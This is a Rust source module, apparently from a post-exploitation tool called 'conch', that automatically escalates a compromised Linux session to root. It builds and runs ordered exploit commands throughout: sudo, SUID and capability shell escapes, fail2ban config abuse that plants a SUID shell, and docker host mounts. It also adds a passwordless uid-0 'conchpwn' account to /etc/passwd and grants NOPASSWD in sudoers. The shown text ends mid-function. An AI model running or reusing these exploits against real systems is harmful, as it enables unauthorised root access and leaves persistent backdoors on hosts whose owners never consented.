//! Autonomous privilege escalation ("get root by itself").
//!
//! Instead of only listing probable privilege-escalation vectors, this module turns the
//! enumeration report into an ordered list of concrete exploit commands, executes them one
//! by one on the session, verifies root from the command output (`id` / `id -u`), and then
//! runs the matching *rootify* command so the interactive session itself becomes a root shell.
//!
//! The recipes are non-interactive variants of the embedded GTFOBins knowledge base plus
//! capability, writable-file and group techniques. Every attempt is recorded (command,
//! status, duration, proof) so the caller can show exactly what was tried.

use std::sync::Arc;
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};

use crate::client::ControlClient;
use crate::privesc::{self, EnumReport};
use crate::util::now_unix;

/// Default per-attempt timeout for the verification command (ms).
pub const DEFAULT_VERIFY_TIMEOUT_MS: u64 = 8_000;
/// Default timeout used to fire a root-shell command (ms). A rootify command that leaves a
/// shell running never returns, so this is pure wait time on the happy path: kept short
/// because the follow-up `id` check queues behind the command until the new shell is up.
pub const DEFAULT_ROOTIFY_TIMEOUT_MS: u64 = 350;
/// Default maximum number of exploit commands executed.
pub const DEFAULT_MAX_ATTEMPTS: usize = 40;
/// Timeout for the `setuid(0)` normalisation commands (they exec a shell and never return).
const FIX_TIMEOUT_MS: u64 = 300;

/// Progress callback used by [`EscalateOptions::on_step`]: receives a short human label before
/// every step (enumeration checks, each exploit attempt, rootify, normalisation, TTY upgrade).
pub type StepCallback = Arc<dyn Fn(&str) + Send + Sync>;

/// One executed exploit attempt.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Attempt {
    /// 1-based order in which the attempt was executed.
    pub rank: u32,
    /// Vector id (`sudo`, `suid`, `capabilities`, `writable`, `groups`).
    pub vector: String,
    /// Short human description (e.g. `sudo vim (NOPASSWD)`).
    pub title: String,
    /// Exact command executed on the target.
    pub command: String,
    /// `root`, `failed` or `timeout`.
    pub status: String,
    pub duration_ms: u64,
    /// Root proof extracted from the output (e.g. `uid=0(root) gid=0(root) ...`), if any.
    pub proof: String,
}

/// Result of an autonomous escalation run.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Escalation {
    pub session: String,
    pub generated_at: u64,
    /// True when root was proven (the verification command ran with euid 0).
    pub root: bool,
    /// True when the interactive session itself is now a root shell (`id -u` == 0).
    pub session_root: bool,
    /// True when the root shell is also a full TTY (PTY): after rooting, the handler's PTY
    /// upgrade is run inside the root shell so it is an interactive `bash` on a fresh pty.
    #[serde(default)]
    pub root_tty: bool,
    /// User name before escalation (from enumeration).
    pub user_before: String,
    /// Winning attempt, when root was obtained.
    pub method: Option<Attempt>,
    /// Every attempt in execution order.
    pub attempts: Vec<Attempt>,
    pub notes: Vec<String>,
}

/// Tuning knobs for [`escalate`].
#[derive(Clone)]
pub struct EscalateOptions {
    pub verify_timeout_ms: u64,
    pub rootify_timeout_ms: u64,
    pub max_attempts: usize,
    /// Optional progress hook (see [`StepCallback`]). The CLI wires it to a spinner so every
    /// action shows a live timer; library callers (MCP, --auto-root) leave it `None`.
    pub on_step: Option<StepCallback>,
}

impl std::fmt::Debug for EscalateOptions {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("EscalateOptions")
            .field("verify_timeout_ms", &self.verify_timeout_ms)
            .field("rootify_timeout_ms", &self.rootify_timeout_ms)
            .field("max_attempts", &self.max_attempts)
            .field("on_step", &self.on_step.is_some())
            .finish()
    }
}

impl Default for EscalateOptions {
    fn default() -> Self {
        Self {
            verify_timeout_ms: DEFAULT_VERIFY_TIMEOUT_MS,
            rootify_timeout_ms: DEFAULT_ROOTIFY_TIMEOUT_MS,
            max_attempts: DEFAULT_MAX_ATTEMPTS,
            on_step: None,
        }
    }
}

impl EscalateOptions {
    /// Report the current step to the progress hook, if any.
    fn step(&self, label: &str) {
        if let Some(cb) = &self.on_step {
            cb(label);
        }
    }
}

/// One planned exploit: a verification command that prints root proof and exits, plus an
/// optional rootify command that leaves the session sitting in a root shell.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Exploit {
    pub vector: String,
    pub title: String,
    pub verify: String,
    pub rootify: Option<String>,
}

/// Does this output prove euid 0?
///
/// Accepts a bare `0` line (`id -u`, python `os.geteuid()`), `uid=0(...)`, `euid=0(...)` and
/// the busybox `uid=0 gid=0 ...` form.
pub fn is_root_output(out: &str) -> bool {
    out.lines().any(|l| {
        let t = l.trim();
        t == "0"
            || t.starts_with("uid=0(")
            || t.starts_with("uid=0 ")
            || t.contains("euid=0(")
            || t.contains("euid=0 ")
    })
}

/// Pull the root-proof line out of an output (or an empty string).
pub fn extract_proof(out: &str) -> String {
    for l in out.lines() {
        let t = l.trim();
        if t.starts_with("uid=0(") || t.contains("euid=0(") || t.starts_with("uid=0 ") {
            return t.to_string();
        }
    }
    if out.lines().any(|l| l.trim() == "0") {
        return "euid=0".to_string();
    }
    String::new()
}

fn norm_bin(bin: &str) -> String {
    let low = bin.to_ascii_lowercase();
    let base = low.split('.').next().unwrap_or(&low).to_string();
    for p in [
        "python3", "python2", "python", "perl", "ruby", "php", "node", "lua", "busybox",
    ] {
        if base.starts_with(p) {
            return p.to_string();
        }
    }
    base
}

/// Non-interactive sudo recipes: `(verify, rootify)` for `sudo -n <path> ...`.
fn sudo_recipe(bin: &str, path: &str) -> Option<(String, Option<String>)> {
    let b = norm_bin(bin);
    let p = format!("sudo -n {path}");
    let pair = |v: String, r: String| Some((v, Some(r)));
    match b.as_str() {
        "bash" | "sh" | "dash" | "zsh" | "ksh" | "ash" => {
            pair(format!("{p} -c id"), p.clone())
        }
        "busybox" => pair(format!("{p} sh -c id"), format!("{p} sh")),
        "env" => pair(format!("{p} id"), format!("{p} /bin/sh")),
        "python" | "python2" | "python3" => pair(
            format!("{p} -c 'import os;os.system(\"id\")'"),
            format!("{p} -c 'import os;os.execl(\"/bin/sh\",\"sh\")'"),
        ),
        "perl" => pair(
            format!("{p} -e 'system(\"id\")'"),
            format!("{p} -e 'exec \"/bin/sh\";'"),
        ),
        "ruby" => pair(
            format!("{p} -e 'system(\"id\")'"),
            format!("{p} -e 'exec \"/bin/sh\"'"),
        ),
        "php" => pair(
            format!("{p} -r 'system(\"id\");'"),
            format!("{p} -r 'system(\"/bin/sh\");'"),
        ),
        "node" => pair(
            format!("{p} -e 'console.log(require(\"child_process\").execSync(\"id\").toString())'"),
            format!("{p} -e 'require(\"child_process\").execSync(\"/bin/sh\",{{stdio:\"inherit\"}})'"),
        ),
        "lua" => pair(
            format!("{p} -e 'os.execute(\"id\")'"),
            format!("{p} -e 'os.execute(\"/bin/sh\")'"),
        ),
        "awk" | "gawk" | "mawk" | "nawk" => pair(
            format!("{p} 'BEGIN{{system(\"id\")}}'"),
            format!("{p} 'BEGIN{{system(\"/bin/sh\")}}'"),
        ),
        "find" => pair(
            format!("{p} . -maxdepth 0 -exec id \\;"),
            format!("{p} . -exec /bin/sh \\; -quit"),
        ),
        "vim" | "vi" | "view" | "nvim" => pair(
            format!("{p} -es -c ':!id' -c ':q!'"),
            format!("{p} -es -c ':!/bin/sh'"),
        ),
        "tar" => pair(
            format!("{p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=id"),
            format!("{p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh"),
        ),
        "zip" => pair(
            format!("{p} /tmp/.conch-z.zip /etc/hosts -T -TT 'sh -c id'"),
            format!("{p} /tmp/.conch-z.zip /etc/hosts -T -TT 'sh -c /bin/sh'"),
        ),
        "sed" => pair(
            format!("{p} -n '1e id' /etc/hosts"),
            format!("{p} -n '1e /bin/sh' /etc/hosts"),
        ),
        "apt" | "apt-get" => pair(
            format!("{p} update -o APT::Update::Pre-Invoke::=id -o Dir::Etc::sourcelist=/dev/null -o Dir::Etc::sourceparts=- -o APT::Get::List-Cleanup=0"),
            format!("{p} update -o APT::Update::Pre-Invoke::=/bin/sh -o Dir::Etc::sourcelist=/dev/null -o Dir::Etc::sourceparts=- -o APT::Get::List-Cleanup=0"),
        ),
        "cp" => pair(
            format!("{p} /etc/passwd /tmp/.conch-pw && echo 'conchpwn::0:0:root:/root:/bin/sh' >> /tmp/.conch-pw && {p} /tmp/.conch-pw /etc/passwd && su -s /bin/sh conchpwn -c id"),
            "su -s /bin/sh conchpwn".to_string(),
        ),
        "tee" => pair(
            format!("echo 'conchpwn::0:0:root:/root:/bin/sh' | {p} -a /etc/passwd >/dev/null && su -s /bin/sh conchpwn -c id"),
            "su -s /bin/sh conchpwn".to_string(),
        ),
        "docker" => pair(
            format!("{p} run --rm -v /:/mnt alpine chroot /mnt id"),
            format!("{p} run --rm -v /:/mnt -i alpine chroot /mnt /bin/sh"),
        ),
        // GTFOBins: `-c <dir> -v restart` makes the root fail2ban server load an attacker-owned
        // config dir; the jail's `actionstart` is then executed as root. Verify writes `id` to a
        // world-readable file; rootify plants a SUID copy of bash (or sh) in /tmp and execs it.
        "fail2ban-client" => {
            let conf = |action: &str| {
                format!(
                    "d=/tmp/.conch-f2b; rm -rf $d; mkdir -p $d/action.d $d/filter.d; \
                     printf '[Definition]\\n' > $d/fail2ban.conf; \
                     printf '[conchpwn]\\nenabled = true\\naction = conchpwn\\n' > $d/jail.local; \
                     printf '[Definition]\\nactionstart = /bin/sh -c \"{action}\"\\n' > $d/action.d/conchpwn.conf; \
                     printf '[Definition]\\n' > $d/filter.d/conchpwn.conf; "
                )
            };
            // What root runs (actionstart): write the `id` proof and plant the SUID shell. The
            // proof is removed and re-created by root because fs.protected_regular (default on
            // Ubuntu/Debian) stops root overwriting a user-owned file in sticky /tmp; the SUID
            // shell is built under a temp name and renamed into place so an earlier root-owned
            // copy is replaced atomically (no "Text file busy" while it is being executed).
            const PLANT: &str = "rm -f /tmp/.conch-f2b-proof; id > /tmp/.conch-f2b-proof 2>&1; chmod 666 /tmp/.conch-f2b-proof; rm -f /tmp/.conch-rootsh.new; cp /bin/bash /tmp/.conch-rootsh.new 2>/dev/null || cp /bin/sh /tmp/.conch-rootsh.new; chmod 4755 /tmp/.conch-rootsh.new; mv -f /tmp/.conch-rootsh.new /tmp/.conch-rootsh";
            let verify = format!(
                "{}rm -f /tmp/.conch-f2b-proof 2>/dev/null; {p} -c $d/ -v restart >/dev/null 2>&1; i=0; while [ ! -s /tmp/.conch-f2b-proof ] && [ $i -lt 40 ]; do sleep 0.1; i=$((i+1)); done; cat /tmp/.conch-f2b-proof 2>/dev/null",
                conf(PLANT)
            );
            // The verify restart already planted /tmp/.conch-rootsh through actionstart, so
            // rootify normally just execs it (no second fail2ban restart). Only when it is
            // missing (e.g. the proof came from a stale file on a rerun) restart fail2ban once
            // more to plant it.
            let rootify = format!(
                "i=0; while [ ! -u /tmp/.conch-rootsh ] && [ $i -lt 12 ]; do sleep 0.1; i=$((i+1)); done; if [ ! -u /tmp/.conch-rootsh ]; then {}{p} -c $d/ -v restart >/dev/null 2>&1; i=0; while [ ! -u /tmp/.conch-rootsh ] && [ $i -lt 60 ]; do sleep 0.1; i=$((i+1)); done; fi; if [ -u /tmp/.conch-rootsh ]; then exec /tmp/.conch-rootsh -p; fi",
                conf(PLANT)
            );
            Some((verify, Some(rootify)))
        }
        "ssh" => Some((
            format!("{p} -o ProxyCommand='id' -o ConnectTimeout=2 x 2>&1"),
            None,
        )),
        _ => None,
    }
}

/// Non-interactive SUID recipes: `(verify, rootify)` for `<suid-path> ...`.
fn suid_recipe(bin: &str, path: &str) -> Option<(String, Option<String>)> {
    let b = norm_bin(bin);
    let pair = |v: String, r: String| Some((v, Some(r)));
    match b.as_str() {
        "bash" | "ksh" | "sh" | "dash" | "ash" => pair(format!("{path} -p -c id"), format!("{path} -p")),
        "find" => pair(
            format!("{path} . -maxdepth 0 -exec id \\;"),
            format!("{path} . -exec /bin/sh -p \\; -quit"),
        ),
        "python" | "python2" | "python3" => pair(
            format!("{path} -c 'import os;print(os.geteuid())'"),
            format!("{path} -c 'import os;os.setgid(0);os.setuid(0);os.execl(\"/bin/sh\",\"sh\")'"),
        ),
        "perl" => pair(
            format!("{path} -e 'print $>,\"\\n\"'"),
            format!(
                "{path} -e '$ENV{{PATH}}=\"/bin:/usr/bin\"; $(=0; $)=0; $<=0; $>=0; exec \"/bin/sh\";'"
            ),
        ),
        "env" => pair(format!("{path} id"), format!("{path} /bin/sh -p")),
        "vim" | "vi" | "view" | "nvim" => pair(
            format!("{path} -es -c ':!id' -c ':q!'"),
            format!("{path} -es -c ':!/bin/sh'"),
        ),
        "awk" | "gawk" | "mawk" | "nawk" => pair(
            format!("{path} 'BEGIN{{system(\"id\")}}'"),
            format!("{path} 'BEGIN{{system(\"/bin/sh\")}}'"),
        ),
        "tar" => pair(
            format!("{path} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=id"),
            format!("{path} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh"),
        ),
        "zip" => pair(
            format!("{path} /tmp/.conch-z.zip /etc/hosts -T -TT 'sh -c id'"),
            format!("{path} /tmp/.conch-z.zip /etc/hosts -T -TT 'sh -c /bin/sh'"),
        ),
        // SUID ruby refuses `-e` ("no -e allowed while running setuid"), so drive it with a
        // tiny script file instead.
        "ruby" => pair(
            format!(
                "printf 'puts Process.euid\\n' > /tmp/.conch-rb.rb && {path} /tmp/.conch-rb.rb"
            ),
            format!(
                "printf 'Process::Sys.setgid(0);Process::Sys.setuid(0);exec \"/bin/sh\"\\n' > /tmp/.conch-rb.rb && exec {path} /tmp/.conch-rb.rb"
            ),
        ),
        // SUID php cannot rely on `system("id")` (the shell it spawns may drop euid); ask php
        // for its own euid and then setgid/setuid(0) before handing over to /bin/sh.
        "php" => pair(
            format!("{path} -r 'echo posix_geteuid(),\"\\n\";'"),
            format!("{path} -r 'posix_setgid(0);posix_setuid(0);system(\"/bin/sh\");'"),
        ),
        "node" => pair(
            format!("{path} -e 'console.log(require(\"child_process\").execSync(\"id\").toString())'"),
            format!("{path} -e 'require(\"child_process\").execSync(\"/bin/sh\",{{stdio:\"inherit\"}})'"),
        ),
        "lua" => pair(
            format!("{path} -e 'os.execute(\"id\")'"),
            format!("{path} -e 'os.execute(\"/bin/sh\")'"),
        ),
        "busybox" => pair(format!("{path} sh -c id"), format!("{path} sh")),
        "sed" => pair(
            format!("{path} -n '1e id' /etc/hosts"),
            format!("{path} -n '1e /bin/sh' /etc/hosts"),
        ),
        _ => None,
    }
}

/// cap_setuid+ep recipes for interpreters: `(verify, rootify)`.
fn cap_recipe(bin: &str, path: &str) -> Option<(String, Option<String>)> {
    let b = norm_bin(bin);
    let pair = |v: String, r: String| Some((v, Some(r)));
    match b.as_str() {
        // cap_setuid alone does not grant CAP_SETGID, so these only call setuid(0): the shell
        // is uid=0(root) with the caller's gid (a full root shell; setgid(0) would EPERM).
        "python" | "python2" | "python3" => pair(
            format!("{path} -c 'import os;os.setuid(0);os.system(\"id\")'"),
            format!("{path} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'"),
        ),
        "perl" => pair(
            format!("{path} -e 'use POSIX qw(setuid); POSIX::setuid(0); system(\"id\");'"),
            format!("{path} -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'"),
        ),
        "ruby" => pair(
            format!("{path} -e 'Process::Sys.setuid(0); system(\"id\")'"),
            format!("{path} -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'"),
        ),
        "php" => pair(
            format!("{path} -r 'posix_setuid(0); system(\"id\");'"),
            format!("{path} -r 'posix_setuid(0); system(\"/bin/sh\");'"),
        ),
        "node" => pair(
            format!("{path} -e 'process.setuid(0); console.log(require(\"child_process\").execSync(\"id\").toString())'"),
            format!("{path} -e 'process.setuid(0); require(\"child_process\").execSync(\"/bin/sh\",{{stdio:\"inherit\"}})'"),
        ),
        _ => None,
    }
}

fn push_unique(plan: &mut Vec<Exploit>, ex: Exploit) {
    if !plan.iter().any(|e| e.verify == ex.verify) {
        plan.push(ex);
    }
}

/// Turn an enumeration report into an ordered, de-duplicated exploit plan.
///
/// Order: generic sudo -> sudo rules -> SUID binaries -> file capabilities -> writable
/// `/etc/passwd` -> writable sudoers -> docker group.
pub fn build_plan(report: &EnumReport) -> Vec<Exploit> {
    let s = &report.summary;
    let mut plan: Vec<Exploit> = Vec::new();

    // ---- sudo
    if !s.sudo_rules.is_empty() {
        // A NOPASSWD ALL rule (or an explicit /usr/bin/id rule) is caught by this first probe.
        push_unique(
            &mut plan,
            Exploit {
                vector: "sudo".into(),
                title: "sudo id (generic)".into(),
                verify: "sudo -n id".into(),
                rootify: Some("sudo -n /bin/sh".into()),
            },
        );
        push_unique(
            &mut plan,
            Exploit {
                vector: "sudo".into(),
                title: "sudo /bin/sh -c id (generic)".into(),
                verify: "sudo -n /bin/sh -c id".into(),
                rootify: Some("sudo -n /bin/sh".into()),
            },
        );
        push_unique(
            &mut plan,
            Exploit {
                vector: "sudo".into(),
                title: "sudo /bin/bash -c id (generic)".into(),
                verify: "sudo -n /bin/bash -c id".into(),
                rootify: Some("sudo -n /bin/bash".into()),
            },
        );
        for rule in privesc::expand_sudo_rules(&s.sudo_rules) {
            if !rule.nopasswd {
                continue; // `sudo -n` cannot answer a password prompt
            }
            let cmd = rule.command.trim();
            if cmd.eq_ignore_ascii_case("ALL") {
                continue; // covered by the generic probes above
            }
            let path = cmd.split_whitespace().next().unwrap_or("");
            if path.is_empty() {
                continue;
            }
            let bin = path.rsplit('/').next().unwrap_or(path);
            if let Some((verify, rootify)) = sudo_recipe(bin, path) {
                push_unique(
                    &mut plan,
                    Exploit {
                        vector: "sudo".into(),
                        title: format!("sudo {bin} (NOPASSWD)"),
                        verify,
                        rootify,
                    },
                );
            }
        }
    }

    // ---- SUID
    for path in &s.suid_bins {
        let bin = path.rsplit('/').next().unwrap_or(path);
        if bin == "pkexec" {
            continue;
        }
        if let Some((verify, rootify)) = suid_recipe(bin, path) {
            push_unique(
                &mut plan,
                Exploit {
                    vector: "suid".into(),
                    title: format!("SUID {bin}"),
                    verify,
                    rootify,
                },
            );
        }
    }

    // ---- file capabilities
    for line in &s.cap_bins {
        let Some((path, caps_raw)) = line.split_once(" cap_") else {
            continue;
        };
        let path = path.trim();
        let caps_raw = format!("cap_{caps_raw}");
        let (caps_part, flags) = match caps_raw.split_once('=') {
            Some((c, f)) => (c.to_string(), f.trim().to_string()),
            None => (caps_raw.clone(), String::new()),
        };
        let has_setuid = caps_part.split(',').any(|c| c.trim() == "cap_setuid");
        if has_setuid && flags.contains('e') {
            let bin = path.rsplit('/').next().unwrap_or(path);
            if let Some((verify, rootify)) = cap_recipe(bin, path) {
                push_unique(
                    &mut plan,
                    Exploit {
                        vector: "capabilities".into(),
                        title: format!("cap_setuid on {bin}"),
                        verify,
                        rootify,
                    },
                );
            }
        }
    }

    // ---- writable /etc/passwd
    if s.writable_files.iter().any(|f| f == "/etc/passwd") {
        push_unique(
            &mut plan,
            Exploit {
                vector: "writable".into(),
                title: "/etc/passwd is writable — add uid-0 user".into(),
                verify: "(grep -q '^conchpwn:' /etc/passwd 2>/dev/null || echo 'conchpwn::0:0:root:/root:/bin/sh' >> /etc/passwd) 2>/dev/null; su -s /bin/sh conchpwn -c id 2>/dev/null || su conchpwn -c id".into(),
                rootify: Some("su -s /bin/sh conchpwn 2>/dev/null || su conchpwn".into()),
            },
        );
    }

    // ---- writable sudoers
    if s.writable_files.iter().any(|f| f == "/etc/sudoers") {
        push_unique(
            &mut plan,
            Exploit {
                vector: "writable".into(),
                title: "/etc/sudoers is writable — grant NOPASSWD".into(),
                verify: "echo \"$(id -un) ALL=(ALL) NOPASSWD: ALL\" >> /etc/sudoers 2>/dev/null; sudo -n id".into(),
                rootify: Some("sudo -n /bin/sh".into()),
            },
        );
    }
    if s.writable_files.iter().any(|f| f == "/etc/sudoers.d/") {
        push_unique(
            &mut plan,
            Exploit {
                vector: "writable".into(),
                title: "/etc/sudoers.d is writable — drop a NOPASSWD rule".into(),
                verify: "echo \"$(id -un) ALL=(ALL) NOPASSWD: ALL\" > /etc/sudoers.d/99-conch 2>/dev/null; chmod 440 /etc/sudoers.d/99-conch 2>/dev/null; sudo -n id".into(),
                rootify: Some("sudo -n /bin/sh".into()),
            },
        );
    }

    // ---- docker group
    if s.docker_group {
        push_unique(
            &mut plan,
            Exploit {
                vector: "groups".into(),
                title: "docker group — mount the host root".into(),
                verify: "docker run --rm -v /:/mnt alpine chroot /mnt id 2>/dev/null".into(),
                rootify: Some("docker run --rm -v /:/mnt -i alpine chroot /mnt /bin/sh".into()),
            },
        );
    }

    plan
}

/// Commands that turn an euid-root shell (`uid=1000 euid=0`) into a full uid=0 root shell by
/// calling `setuid(0)` from an interpreter that inherits euid 0, then exec'ing a fresh shell.
const REAL_ROOT_FIXES: &[&str] = &[
    "python3 -c 'import os;os.setgid(0);os.setuid(0);os.execl(\"/bin/sh\",\"sh\")'",
    "python -c 'import os;os.setgid(0);os.setuid(0);os.execl(\"/bin/sh\",\"sh\")'",
    "perl -e '$ENV{PATH}=\"/bin:/usr/bin\"; $(=0; $)=0; $<=0; $>=0; exec \"/bin/sh\";'",
    "ruby -e 'Process::Sys.setgid(0);Process::Sys.setuid(0);exec \"/bin/sh\"'",
    "php -r 'posix_setgid(0);posix_setuid(0);system(\"/bin/sh\");'",
    // setpriv works on hosts without any interpreter: util-linux ships it on
    // Debian/Ubuntu/Arch/Fedora and busybox provides the same applet on Alpine/minimal images.
    "setpriv --reuid=0 --regid=0 --clear-groups /bin/sh",
];

/// Inspect the session's `id` output: returns `(euid_is_zero, real_uid_is_zero)`.
async fn id_root_state(client: &ControlClient, session: &str) -> (bool, bool) {
    let out = match client.run(session, "id", Some(4_000)).await {
        Ok(r) if !r.timed_out => r.output,
        _ => return (false, false),
    };
    let mut euid = false;
    let mut real = false;
    for l in out.lines() {
        let t = l.trim();
        if t == "0" || t.contains("uid=0(") || t.contains("euid=0(") || t.starts_with("uid=0 ") {
            euid = true;
        }
        if t.starts_with("uid=0(") || t.starts_with("uid=0 ") {
            real = true;
        }
    }
    (euid, real)
}

/// Make the (root) shell a full TTY: ask the handler to run its PTY upgrade inside the current
/// shell. Idempotent — a shell that already has a PTY only gets `TERM` fixed. Returns true when
/// the session reports a TTY afterwards; otherwise records a note and returns false.
async fn ensure_root_tty(client: &ControlClient, session: &str, notes: &mut Vec<String>) -> bool {
    let mut last_err = String::new();
    for attempt in 0..3 {
        match client.upgrade(session).await {
            Ok(v) => {
                if v.get("tty").and_then(|x| x.as_bool()).unwrap_or(false) {
                    return true;
                }
                last_err =
                    "no PTY launcher (python/script/socat/helper) worked on the target".into();
            }
            Err(e) => last_err = e,
        }
        if attempt < 2 {
            tokio::time::sleep(Duration::from_millis(250)).await;
        }
    }
    notes.push(format!(
        "root shell is not a full TTY: the PTY upgrade failed ({last_err}) — run `conch upgrade {session}` to retry"
    ));
    false
}

/// Checks whose findings feed the exploit plan. A timeout/error in one of these means the
/// report may be missing vectors (cold or slow target on the first pass).
const PLAN_CHECKS: [&str; 5] = ["identity", "sudo", "suid", "capabilities", "writable"];

/// True when the report may be incomplete because a plan-relevant check timed out or failed.
fn report_is_incomplete(report: &EnumReport) -> bool {
    if report.summary.uid.is_empty() {
        return true;
    }
    report.checks.iter().any(|c| {
        (c.status == "timeout" || c.status == "error") && PLAN_CHECKS.contains(&c.id.as_str())
    })
}

/// Should a failed escalation be retried with a fresh enumeration pass?
///
/// Yes when the report was built from timed-out/failed plan checks, or when every exploit
/// candidate timed out (a slow first run, e.g. a cold `sudo`/SUID binary).
fn escalation_needs_retry(first: &Escalation, report: &EnumReport) -> bool {
    if first.root {
        return false;
    }
    if report_is_incomplete(report) {
        return true;
    }
    !first.attempts.is_empty() && first.attempts.iter().all(|a| a.status == "timeout")
}

/// Autonomous escalation using an existing enumeration report.
///
/// If the first pass does not get root and looks like it ran into timeouts (incomplete
/// enumeration or every candidate timed out), the session is enumerated once more and the plan
/// is retried — so the first `conch root` on a cold/slow target still works without running
/// `conch analyze` first.
pub async fn escalate_with_report(
    client: &ControlClient,
    session: &str,
    report: &EnumReport,
    opts: &EscalateOptions,
) -> Result<Escalation, String> {
    let first = escalate_with_report_once(client, session, report, opts).await?;
    if !escalation_needs_retry(&first, report) {
        return Ok(first);
    }
    opts.step("retrying with a fresh full enumeration");
    let on_step = opts
        .on_step
        .as_deref()
        .map(|cb| cb as &(dyn Fn(&str) + Send + Sync));
    let fresh = privesc::enumerate_watched(client, session, None, on_step).await?;
    let second = run_plan(
        client,
        session,
        &fresh,
        opts,
        &[],
        Vec::new(),
        Vec::new(),
        true,
    )
    .await?;
    if second.root || second.attempts.len() >= first.attempts.len() {
        Ok(second)
    } else {
        Ok(first)
    }
}

/// One escalation pass over an already-collected enumeration report.
async fn escalate_with_report_once(
    client: &ControlClient,
    session: &str,
    report: &EnumReport,
    opts: &EscalateOptions,
) -> Result<Escalation, String> {
    run_plan(
        client,
        session,
        report,
        opts,
        &[],
        Vec::new(),
        Vec::new(),
        true,
    )
    .await
}

/// Run the exploit plan derived from `report`, skipping candidates whose verify command is in
/// `already_tried` (tried in an earlier phase). `attempts` / `notes` carry earlier phases'
/// results so the final report lists every attempt in order. `final_pass` controls whether the
/// "nothing tried / stopped after N" notes are added (intermediate phases of [`escalate`] stay
/// quiet because another phase follows).
#[allow(clippy::too_many_arguments)]
async fn run_plan(
    client: &ControlClient,
    session: &str,
    report: &EnumReport,
    opts: &EscalateOptions,
    already_tried: &[String],
    mut attempts: Vec<Attempt>,
    mut notes: Vec<String>,
    final_pass: bool,
) -> Result<Escalation, String> {
    let user_before = report.summary.user.clone();
    let plan = build_plan(report);
    let max = opts.max_attempts.max(1);
    let budget = max.saturating_sub(attempts.len());
    let pending: Vec<&Exploit> = plan
        .iter()
        .filter(|ex| !already_tried.iter().any(|t| t == &ex.verify))
        .collect();
    let total_pending = pending.len();
    let tried_here = total_pending.min(budget);

    for ex in pending.into_iter().take(budget) {
        opts.step(&format!("trying {} [{}]", ex.title, ex.vector));
        let started = Instant::now();
        let run = match client
            .run(session, &ex.verify, Some(opts.verify_timeout_ms))
            .await
        {
            Ok(r) => r,
            Err(e) => return Err(format!("escalation attempt failed to run: {e}")),
        };
        let out = run.output.trim().to_string();
        let root = !run.timed_out && is_root_output(&out);
        let status = if root {
            "root"
        } else if run.timed_out {
            "timeout"
        } else {
            "failed"
        };
        let attempt = Attempt {
            rank: (attempts.len() + 1) as u32,
            vector: ex.vector.clone(),
            title: ex.title.clone(),
            command: ex.verify.clone(),
            status: status.to_string(),
            duration_ms: started.elapsed().as_millis() as u64,
            proof: if root {
                extract_proof(&out)
            } else {
                String::new()
            },
        };
        attempts.push(attempt.clone());

        if root {
            let mut session_root = false;
            let mut real_root = false;
            if let Some(rootify) = &ex.rootify {
                opts.step(&format!(
                    "root proven by {} · spawning the root shell",
                    ex.title
                ));
                // The root-shell command normally does not return (it leaves a shell reading
                // the session), so a short timeout here is expected and fine.
                let _ = client
                    .run(session, rootify, Some(opts.rootify_timeout_ms))
                    .await;
                // The `id` Run queues behind the rootify command and is only answered once the
                // new shell is reading the session, so the first check needs no sleep.
                opts.step("waiting for the root shell to answer");
                for attempt in 0..3 {
                    if attempt > 0 {
                        tokio::time::sleep(Duration::from_millis(150)).await;
                    }
                    let (euid, real) = id_root_state(client, session).await;
                    if euid {
                        session_root = true;
                        real_root = real;
                        break;
                    }
                }
                // SUID shells often keep the caller's real uid (`uid=1000 euid=0`). Normalise to a
                // full uid=0 shell when an interpreter is available on the target.
                if session_root && !real_root {
                    for fix in REAL_ROOT_FIXES {
                        let tool = fix.split_whitespace().next().unwrap_or("helper");
                        opts.step(&format!(
                            "root shell has euid 0 only · normalising to uid 0 ({tool})"
                        ));
                        let _ = client
                            .run(
                                session,
                                fix,
                                Some(opts.rootify_timeout_ms.min(FIX_TIMEOUT_MS)),
                            )
                            .await;
                        let mut fixed = false;
                        for attempt in 0..2 {
                            if attempt > 0 {
                                tokio::time::sleep(Duration::from_millis(150)).await;
                            }
                            let (euid, real) = id_root_state(client, session).await;
                            if euid && real {
                                real_root = true;
                                fixed = true;
                                break;
                            }
                        }
                        if fixed {
                            break;
                        }
                    }
                }
                if session_root && !real_root {
                    notes.push(format!(
                        "root shell is euid-root only (real uid is still {}): it can do everything root can, but `id` shows uid={} euid=0. Run `python3 -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'` inside it for a full uid=0 shell.",
                        if report.summary.uid.is_empty() { "?" } else { &report.summary.uid },
                        if report.summary.uid.is_empty() { "?" } else { &report.summary.uid }
                    ));
                }
            }
            if !session_root {
                notes.push(format!(
                    "root was proven by the command, but the session itself is still uid {} — run the exploit command manually (e.g. `{}`) to keep an interactive root shell",
                    if report.summary.uid.is_empty() { "?" } else { &report.summary.uid },
                    ex.rootify.clone().unwrap_or_else(|| ex.verify.clone())
                ));
            }
            // Give the root shell the same full-TTY treatment as a normal session: run the
            // handler's PTY upgrade inside the freshly spawned root shell.
            let root_tty = if session_root {
                opts.step("upgrading the root shell to a full TTY");
                ensure_root_tty(client, session, &mut notes).await
            } else {
                false
            };
            return Ok(Escalation {
                session: session.to_string(),
                generated_at: now_unix(),
                root: true,
                session_root,
                root_tty,
                user_before,
                method: Some(attempt),
                attempts,
                notes,
            });
        }
    }

    if final_pass {
        if tried_here < total_pending {
            notes.push(format!(
                "stopped after {max} of {} candidate(s) — raise --max-attempts to try the rest",
                attempts.len() + total_pending - tried_here
            ));
        }
        if attempts.is_empty() {
            notes.push(
                "enumeration found no auto-exploitable vector (NOPASSWD sudo, exploitable SUID, cap_setuid interpreter, writable /etc/passwd or sudoers, docker group)".into(),
            );
        }
    }
    Ok(Escalation {
        session: session.to_string(),
        generated_at: now_unix(),
        root: false,
